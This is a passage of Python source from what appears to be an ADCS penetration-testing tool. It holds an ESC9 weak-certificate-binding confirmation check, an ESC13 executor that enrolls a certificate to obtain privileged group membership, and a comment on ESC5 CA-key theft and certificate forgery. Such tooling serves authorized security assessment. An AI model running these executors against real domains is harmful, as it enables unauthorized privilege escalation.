      KDC_ERR_CLIENT_NOT_TRUSTED): indeterminate (data gap) — never a hardened or a
      defensive-control claim.

    HARD SAFETY BOUNDARY: strictly LESS invasive than the ESC9 executor
    (``run_esc9``), which plants shadow credentials on a victim, swaps its UPN and
    restores it. This canary mints and uses ONLY the enrolling principal's own
    identity (a TGT it could already obtain with its password), so it gains no
    privilege it did not already hold. The issued self certificate is the same
    durable-credential residue as the ESC15 canary, disclosed + revocable via
    ``request_certificate_native``'s ``ledger_*`` fields; this runner adds no second
    disclosure.

    Returns:
        An :class:`EscResult` whose ``evidence['verdict']`` is one of
        ``confirmed_vulnerable`` / ``hardened`` / ``indeterminate``. ``success`` is
        True ONLY for ``confirmed_vulnerable``.
    """
    out = _output_dir(config, "esc9_confirm")

    # Subject = self: NO upn (no SAN target), NO on_behalf_of (no agent envelope).
    # The template carries CT_FLAG_NO_SECURITY_EXTENSION, so the issued certificate
    # has no SID extension; with no SAN UPN the DC falls back to the implicit
    # (UPN-from-subject) mapping — exactly the mapping SCBE Full refuses.
    req_cfg = _request_cfg(config)

    print_info(
        "ESC9 confirmation: enrolling a self-subject certificate with no SID "
        "security extension and PKINIT as self (non-destructive: no shadow "
        "credentials, no UPN swap, no privileged identity is minted)."
    )

    try:
        req = await request_certificate_native(req_cfg, out)
    except Exception as exc:
        telemetry.capture_exception(exc)
        print_exception(exception=exc)
        return EscResult(
            success=False,
            esc=config.esc,
            error=str(exc),
            evidence={
                "verdict": "indeterminate",
                "confirm_only": True,
                "reason": f"certificate request raised: {exc}",
            },
        )

    base_evidence = {
        "confirm_only": True,
        "request_id": req.request_id,
        "disposition": req.disposition,
    }

    if not req.success:
        if req.disposition == _CR_DISP_UNDER_SUBMISSION:
            print_warning(
                "ESC9 confirmation indeterminate: the CA held the request for "
                "manager approval, so the certificate binding can be neither "
                "confirmed nor ruled out."
            )
            return EscResult(
                success=False,
                esc=config.esc,
                error=req.error or "request pending manager approval",
                evidence={
                    **base_evidence,
                    "verdict": "indeterminate",
                    "reason": "request pending manager approval (data gap)",
                },
            )
        print_warning(
            "ESC9 confirmation attempted: the CA did not issue the certificate."
        )
        return EscResult(
            success=False,
            esc=config.esc,
            error=req.error or "certificate not issued",
            evidence={
                **base_evidence,
                "verdict": "indeterminate",
                "reason": req.error or "certificate not issued",
            },
        )

    # Issued: PKINIT as self and read the DC's certificate-binding decision.
    auth_cfg = CertAuthConfig(
        domain=config.domain,
        kdc_ip=config.dc_ip,
        pfx_path=req.pfx_path,
        pfx_password=req.pfx_password or "",
        username=config.username.split("@")[0] if config.username else None,
    )
    try:
        auth = await authenticate_with_cert_native(auth_cfg, out)
    except Exception as exc:
        telemetry.capture_exception(exc)
        print_exception(exception=exc)
        return EscResult(
            success=False,
            esc=config.esc,
            error=str(exc),
            evidence={
                **base_evidence,
                "verdict": "indeterminate",
                "reason": f"PKINIT raised: {exc}",
            },
        )

    if getattr(auth, "certificate_binding_refused", False):
        # Code 66 — the DC enforces strong certificate binding and refused the
        # implicit mapping. An honest HARDENED positive control, not a failure.
        print_success(
            "ESC9 not confirmed (hardened): the domain controller enforces strong "
            "certificate binding and refused the no-SID certificate mapping "
            "(KB5014754)."
        )
        return EscResult(
            success=False,
            esc=config.esc,
            error=auth.error,
            evidence={
                **base_evidence,
                "verdict": "hardened",
                "certificate_binding_refused": True,
                "reason": auth.error
                or (
                    "the domain controller enforces strong certificate binding "
                    "(KB5014754): a certificate with no SID extension is refused"
                ),
            },
        )

    if auth.success:
        print_success(
            "ESC9 CONFIRMED (weak binding): a self-subject certificate carrying no "
            "SID extension authenticated via the implicit mapping, so the domain "
            "controller accepts weak certificate binding."
        )
        return EscResult(
            success=True,
            esc=config.esc,
            evidence={
                **base_evidence,
                "verdict": "confirmed_vulnerable",
                "severity": "HIGH",
                "reason": (
                    "a certificate with no SID extension authenticated via the "
                    "implicit mapping, so the domain controller accepts weak "
                    "certificate binding"
                ),
            },
        )

    print_warning(
        "ESC9 confirmation indeterminate: PKINIT neither succeeded nor was refused "
        "by strong certificate binding."
    )
    return EscResult(
        success=False,
        esc=config.esc,
        error=auth.error or "PKINIT did not succeed",
        evidence={
            **base_evidence,
            "verdict": "indeterminate",
            "reason": auth.error
            or "PKINIT neither succeeded nor was refused by strong binding",
        },
    )


# ---------------------------------------------------------------------------
# ESC5 has no enrollment-based executor here. Its exploitation IS "take control
# of a CA-level object, steal the CA private key, and forge a certificate
# offline" — the CA-key-theft-and-forge chain implemented by
# `cli/adcs_exploitation.py::adcs_golden_cert` (native CA backup +
# `forge_certificate_native`). The attack-path executor dispatches `adcsesc5` to
# that working implementation directly (`cli/attack_path_execution.py`), so this
# module carries no separate, drift-prone ESC5 body.
#
# `adcsesc5` is `support_kind="supported"` in attack_step_catalog.py: the
# disclosure gate is closed. The `ca_backup.py` / `cert_forge.py` primitives now
# register four environment changes in the ledger — the exfiltrated CA private
# key and the forged certificate (both `manual_required`: a forged certificate
# has no request ID, is absent from the CA database, and only CA key rotation
# removes it), and the transient service + temp key file on the CA host (removed
# and VERIFIED, then `reverted_confirmed`; `manual_required` if a removal could
# not be confirmed). Disclosure lives in the primitives so BOTH callers — the
# ESC5 executor dispatch and the live `adcs_golden_cert` — inherit it. Validated
# in the GOAD lab (`tests/lab/cases/adcs/goad_ca_backup_native.py`). See
# BACKLOG.md § "ESC5 (CA key theft + offline forge)".
# ---------------------------------------------------------------------------


async def run_esc13(config: EscConfig) -> EscResult:
    """ESC13: enroll in template with linked issuance-policy group OID.

    The issued cert embeds the group's SID, granting effective group membership
    during Kerberos authentication (the KDC adds the group to the PAC).
    Exploitation is a plain enrollment — no on-behalf-of, no template write.
    The linked privileged group is set by the template's msPKI-Certificate-Policy OID.
    """
    out = _output_dir(config, "esc13")
    try:
        req = await request_certificate_native(
            _request_cfg(config, upn=config.target_upn), out
        )
    except Exception as exc:
        telemetry.capture_exception(exc)
        print_exception(exception=exc)
        return EscResult(success=False, esc=13, error=str(exc))
    if not req.success:
        return EscResult(
            success=False, esc=13, error=req.error or "cert request failed"
        )

    print_info(
        "ESC13: certificate issued — embedded group OID grants privileged group membership at logon"
    )
    return await _pkinit(config, req.pfx_path, req.pfx_password or "", out)
